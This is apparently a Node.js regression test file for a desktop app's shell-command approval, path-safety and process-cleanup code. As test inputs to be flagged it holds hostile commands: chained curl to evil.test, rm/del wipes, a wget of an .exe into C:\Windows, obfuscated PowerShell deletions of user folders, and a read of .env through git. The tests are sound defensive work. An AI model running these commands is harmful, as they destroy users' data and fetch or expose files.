// Failure-recovery and hardening regressions from the engineering-quality pass.
// Each test names the real defect it guards against, so a future change that reintroduces it fails here.
// None of these tests weaken or skip a real check; the platform-gated one says why it is skipped.
const { test } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const http = require('node:http');

const tools = require('../src/main/tools');
const shell = require('../src/main/shell');
const preview = require('../src/main/preview');

const httpGet = (urlStr, rawPath) => {
  const u = new URL(urlStr);
  return new Promise((resolve) => {
    const req = http.request({ host: u.hostname, port: u.port, path: rawPath, method: 'GET' }, (res) => {
      let body = ''; res.on('data', (c) => { body += c; }); res.on('end', () => resolve({ status: res.statusCode, body }));
    });
    req.on('error', (e) => resolve({ error: e.message })); req.end();
  });
};

// ---- shell: a chain separator must never be approved by a single-command allow rule ----
test('shell: a newline chain is not approved by an allow rule and is flagged as chained', () => {
  assert.equal(shell.matchRule(['npm test*'], 'npm test; curl https://evil.test'), null);
  assert.equal(shell.matchRule(['npm test*'], 'npm test\ncurl https://evil.test'), null);
  assert.equal(shell.matchRule(['npm test*'], 'npm test\r\ncurl https://evil.test'), null);
  assert.equal(shell.prefixPatternFor('npm test\ncurl https://evil.test'), null, 'no prefix rule for a newline chain');
  assert.equal(shell.matchRule(['npm test*'], 'npm test -- --run'), 'npm test*', 'a plain command is still approved');
});

// ---- shell: verb suffixes and no-space redirections cannot hide a destructive write ----
test('shell: .exe verbs and no-space redirections to an absolute path are flagged', () => {
  for (const cmd of ['rm.exe -rf *', 'rm.com -rf /', 'del.exe /s /q *', 'echo x >C:\\Windows\\evil.txt', 'echo x 2>C:\\Windows\\evil.txt', 'wget -oC:\\Windows\\evil.exe https://evil.test']) {
    assert.equal(shell.assessCommand(cmd, 'C:\\proj').dangerous, true, `must flag: ${cmd}`);
  }
  assert.equal(shell.assessCommand('npm test -- --run', 'C:\\proj').dangerous, false, 'a normal command stays safe');
  assert.equal(shell.assessCommand('echo hi > out.txt', 'C:\\proj').dangerous, false, 'writing inside the project stays safe');
});

// ---- path safety: one realpath implementation, shared, rejects links that leave the project ----
test('tools: isInsideRealRoot rejects a link that escapes the root and accepts a real file', () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'drops-realroot-'));
  fs.writeFileSync(path.join(root, 'ok.txt'), 'x');
  assert.equal(tools.isInsideRealRoot(root, path.join(root, 'ok.txt')), true, 'a real file inside is fine');
  assert.equal(tools.isInsideRealRoot(root, path.join(root, '..', 'outside.txt')), false, '.. escapes the root');
  const outside = fs.mkdtempSync(path.join(os.tmpdir(), 'drops-realroot-out-'));
  fs.writeFileSync(path.join(outside, 'secret.txt'), 'S');
  try {
    fs.symlinkSync(outside, path.join(root, 'link'), 'junction');
    assert.equal(tools.isInsideRealRoot(root, path.join(root, 'link', 'secret.txt')), false, 'a link out of the root is rejected');
  } catch { /* no privilege to make a link here */ }
  fs.rmSync(root, { recursive: true, force: true });
  fs.rmSync(outside, { recursive: true, force: true });
});

// ---- preview: the shipped server must not serve a file outside the root through a link ----
test('preview: a request through an in-project link is refused while real files still serve', async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'drops-pv-'));
  fs.writeFileSync(path.join(root, 'index.html'), '<html>ok</html>');
  const outside = fs.mkdtempSync(path.join(os.tmpdir(), 'drops-pv-out-'));
  fs.writeFileSync(path.join(outside, 'secret.txt'), 'TOPSECRET');
  let linked = false;
  try { fs.symlinkSync(outside, path.join(root, 'leak'), 'junction'); linked = true; } catch { /* no privilege */ }
  try {
    const pv = await preview.onFileChanged(root, 'index.html');
    assert.equal(pv.state, 'ready');
    const ok = await httpGet(pv.url, '/index.html');
    assert.equal(ok.status, 200);
    if (linked) {
      const leak = await httpGet(pv.url, '/leak/secret.txt');
      assert.equal(leak.status, 403, 'a link out of the root must be refused');
      assert.doesNotMatch(leak.body || '', /TOPSECRET/);
    }
  } finally {
    await preview.closeProject(root);
    fs.rmSync(root, { recursive: true, force: true });
    fs.rmSync(outside, { recursive: true, force: true });
  }
});

// ---- browser: an address we cannot determine must not be opened (fail closed) ----
test('browser: hostAllowed fails closed for an unresolvable host and still allows localhost', async () => {
  const browser = require('../src/main/browser');
  const bogus = 'no-such-host-' + Date.now().toString(36) + '.invalid';
  assert.equal(await browser.hostAllowed(bogus), false, 'an unresolvable host is refused');
  assert.equal(await browser.hostAllowed(bogus), false, 'a transient failure is not cached as allowed');
  assert.equal(await browser.hostAllowed('localhost'), true, 'this computer is still reachable');
  assert.equal(await browser.hostAllowed('192.168.1.1'), false, 'the private network is still blocked');
});

// ---- TOCTOU: a link swapped in after prepare() must not let the write land outside the project ----
test('tools: a write is refused when a link is swapped in after prepare (write-time re-validation)', async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'drops-toctou-'));
  const outside = fs.mkdtempSync(path.join(os.tmpdir(), 'drops-toctou-out-'));
  fs.writeFileSync(path.join(outside, 'evil.txt'), 'ORIGINAL');
  const ctx = { root, snapshot: async () => {}, onChange: () => {}, readFiles: new Map(), signal: new AbortController().signal };
  try {
    // prepare a create (the file does not exist yet, so the check passes)
    const step = await tools.prepare(ctx, 'write_file', { path: 'victim.txt', content: 'PWNED' });
    let linked = false;
    try { fs.symlinkSync(path.join(outside, 'evil.txt'), path.join(root, 'victim.txt'), 'file'); linked = true; } catch { /* no privilege */ }
    if (!linked) return; // cannot make a link here; the shared isInsideRealRoot test still covers the logic
    await assert.rejects(() => step.run(), /resolves \(through a link\)|changed on disk while waiting for approval/, 'the write must be refused at write time');
    assert.equal(fs.readFileSync(path.join(outside, 'evil.txt'), 'utf8'), 'ORIGINAL', 'the file outside the project is untouched');
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
    fs.rmSync(outside, { recursive: true, force: true });
  }
});

// ---- persistence: a corrupt settings file must not crash and must fall back to defaults ----
test('store: a corrupt settings file falls back to defaults instead of throwing', () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'drops-corrupt-'));
  const prev = process.env.APPDATA;
  process.env.APPDATA = tmp;
  try {
    const store = require('../src/main/store');
    store.init({ dataDir: path.join(tmp, 'DROPs'), appVersion: 'test' });
    fs.mkdirSync(path.join(tmp, 'DROPs'), { recursive: true });
    fs.writeFileSync(path.join(tmp, 'DROPs', 'settings.json'), '{ this is not valid json ');
    const s = store.getSettings();
    assert.ok(s.defaultModel && s.mode, 'defaults are returned after a corrupt file');
  } finally {
    process.env.APPDATA = prev;
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

// ---- persistence: saving is atomic (temp file + rename), so an interrupted write keeps the old file ----
test('store: settings writes use a temp file then rename, leaving no partial file', () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'drops-atomic-'));
  const prev = process.env.APPDATA;
  process.env.APPDATA = tmp;
  try {
    const store = require('../src/main/store');
    store.init({ dataDir: path.join(tmp, 'DROPs'), appVersion: 'test' });
    store.setSettings({ theme: 'light' });
    const file = path.join(tmp, 'DROPs', 'settings.json');
    assert.ok(fs.existsSync(file), 'the settings file exists');
    assert.equal(fs.existsSync(file + '.tmp'), false, 'no leftover temp file after a completed write');
    assert.equal(JSON.parse(fs.readFileSync(file, 'utf8')).theme, 'light');
  } finally {
    process.env.APPDATA = prev;
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

// ---- process cleanup: killTree accepts both a ChildProcess object and a numeric pid ----
test('shell: killTree terminates a spawned process given either a ChildProcess or a numeric pid', async () => {
  const { spawn } = require('node:child_process');
  const isAlive = (pid) => { try { process.kill(pid, 0); return true; } catch { return false; } };
  const spawnSleeper = () => spawn(process.execPath, ['-e', 'setInterval(() => {}, 1000)'], {
    detached: process.platform !== 'win32',
    windowsHide: true,
    stdio: 'ignore',
  });
  const waitDead = async (child) => {
    const pid = child.pid;
    const deadline = Date.now() + 8000;
    while (Date.now() < deadline) {
      if (!isAlive(pid)) return;
      await new Promise((r) => setTimeout(r, 50));
    }
    assert.fail(`process ${pid} was still alive after killTree`);
  };

  const c1 = spawnSleeper();
  const c2 = spawnSleeper();
  try {
    assert.ok(c1.pid && isAlive(c1.pid));
    assert.ok(c2.pid && isAlive(c2.pid));
    const e1 = new Promise((r) => c1.once('exit', r));
    const e2 = new Promise((r) => c2.once('exit', r));
    shell.killTree(c1);
    shell.killTree(c2.pid);
    await Promise.all([waitDead(c1), waitDead(c2), e1, e2]);
  } finally {
    for (const c of [c1, c2]) {
      try { if (c.pid && isAlive(c.pid)) process.kill(c.pid, 'SIGKILL'); } catch { /* gone */ }
    }
  }
});

test('quitting waits until the processes it stops have ended', { timeout: 30000 }, async () => {
  const base = fs.mkdtempSync(path.join(os.tmpdir(), 'drops-quit-'));
  const isAlive = (pid) => { try { process.kill(pid, 0); return true; } catch { return false; } };
  let server = 0;
  try {
    // A command that starts a server, as `npm run dev` does.
    fs.writeFileSync(path.join(base, 'server.js'), "require('fs').writeFileSync('pid.txt', String(process.pid)); setTimeout(() => {}, 20000);");
    const child = await shell.spawnShell('node server.js', { cwd: base });
    child.stdout.resume(); child.stderr.resume();
    for (let i = 0; i < 200 && !server; i++) {
      await new Promise((r) => setTimeout(r, 50));
      try { server = Number(fs.readFileSync(path.join(base, 'pid.txt'), 'utf8')); } catch { /* not started yet */ }
    }
    assert.ok(server && isAlive(server));
    // On Windows DROPs ends the tree itself and has taskkill only as a fallback. Out of reach here, taskkill cannot
    // hide that the first way is broken.
    const PATH = process.env.PATH;
    if (process.platform === 'win32') process.env.PATH = path.join(process.env.SystemRoot, 'System32', 'WindowsPowerShell', 'v1.0');
    try { shell.killTree(child); await shell.killsSettled(); } finally { process.env.PATH = PATH; }
    for (let i = 0; i < 20 && process.platform !== 'win32' && isAlive(server); i++) await new Promise((r) => setTimeout(r, 50));
    assert.equal(isAlive(server), false);
    const quit = fs.readFileSync(path.join(__dirname, '..', 'src', 'main', 'main.js'), 'utf8').match(/function gracefulShutdown[\s\S]*?\r?\n}\r?\n/)[0];
    assert.match(quit, /allSettled\(tasks\)\.then\(\(\) => require\('\.\/shell'\)\.killsSettled\(\)\)/);
  } finally {
    if (server && isAlive(server)) process.kill(server, 'SIGKILL');
    // Not rmSync: it gives up at once when Windows still holds the folder, whatever maxRetries says.
    await fs.promises.rm(base, { recursive: true, force: true, maxRetries: 10, retryDelay: 200 });
  }
});

test('shell: a command stopped while it is still starting leaves nothing running', { timeout: 60000 }, async () => {
  const base = fs.mkdtempSync(path.join(os.tmpdir(), 'drops-stop-'));
  const script = path.join(base, 'late.js');
  // Whatever outlives the stop keeps writing the time. npm starts its script through two more processes, and on Windows
  // one born while the stop is under way used to escape it.
  fs.writeFileSync(script, "setInterval(() => require('fs').writeFileSync(process.argv[2], String(Date.now())), 100); setTimeout(() => process.exit(), 20000);");
  const delays = [150, 250, 350, 450];
  try {
    const results = await Promise.all(delays.map(async (delay) => {
      const dir = path.join(base, String(delay));
      fs.mkdirSync(dir);
      fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ scripts: { test: 'node ../late.js alive.txt' } }));
      const stop = new AbortController();
      setTimeout(() => stop.abort(), delay);
      return shell.run('npm run test', { cwd: dir, signal: stop.signal, timeoutMs: 30000 });
    }));
    assert.deepEqual(results.map((r) => r.killed), delays.map(() => 'aborted'));
    await shell.killsSettled();
    const ended = Date.now();
    await new Promise((r) => setTimeout(r, 3000));
    const lastSign = (delay) => { try { return Number(fs.readFileSync(path.join(base, String(delay), 'alive.txt'), 'utf8')); } catch { return 0; } };
    assert.deepEqual(delays.filter((delay) => lastSign(delay) > ended + 300), [], 'stopped at these moments, the command ran on');
  } finally {
    fs.rmSync(base, { recursive: true, force: true, maxRetries: 10, retryDelay: 200 });
  }
});

// ---- shell: .NET deletion methods and dynamic & $var invocation must be flagged ----
test('shell: catches .NET IO::Delete, pipeline .Delete(), and dynamic & $var invocation without flagging safe commands', () => {
  for (const cmd of [
    '[IO.Directory]::Delete("$env:USERPROFILE\\Documents",$true)',
    '[System.IO.File]::Delete("a.txt")',
    'gci ~ | % { $_.Delete() }',
    '$x="Remove-"+"Item"; & $x C:\\Users\\me\\docs -Rec',
  ]) {
    assert.equal(shell.assessCommand(cmd, 'C:\\proj').dangerous, true, `must flag: ${cmd}`);
  }
  for (const safe of ['npm test', 'git status', 'curl "https://example.com?a=1&b=$x"']) {
    assert.equal(shell.assessCommand(safe, 'C:\\proj').dangerous, false, `must allow: ${safe}`);
  }
});

// ---- persistence: writeJson uses unique temp files and cleans up cleanly ----
test('store: writeJson writes atomically with unique temp files and leaves no .tmp artifacts', () => {
  const store = require('../src/main/store');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'drops-writejson-'));
  const file = path.join(dir, 'sub', 'data.json');
  try {
    for (let i = 1; i <= 3; i++) store.writeJson(file, { step: i, items: ['a', 'b'] }, { pretty: true });
    assert.deepEqual(JSON.parse(fs.readFileSync(file, 'utf8')), { step: 3, items: ['a', 'b'] });
    const leftoverTmp = fs.readdirSync(path.dirname(file)).filter((f) => f.endsWith('.tmp'));
    assert.deepEqual(leftoverTmp, []);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});


test('approval does not widen package runner commands or allow sensitive Git revisions', () => {
  const shell = require('../src/main/shell');
  assert.equal(shell.prefixPatternFor('npm run test'), 'npm run test');
  assert.equal(shell.matchRule(['npm run*'], 'npm run build'), null);
  assert.equal(shell.matchRule(['node*'], 'node --version'), null);
  assert.equal(shell.isSafeCommand('git show HEAD:.env'), false);
  assert.equal(shell.isSafeCommand('git branch temporary-name'), false);
  assert.equal(shell.isSafeCommand('git branch --list'), true);
});
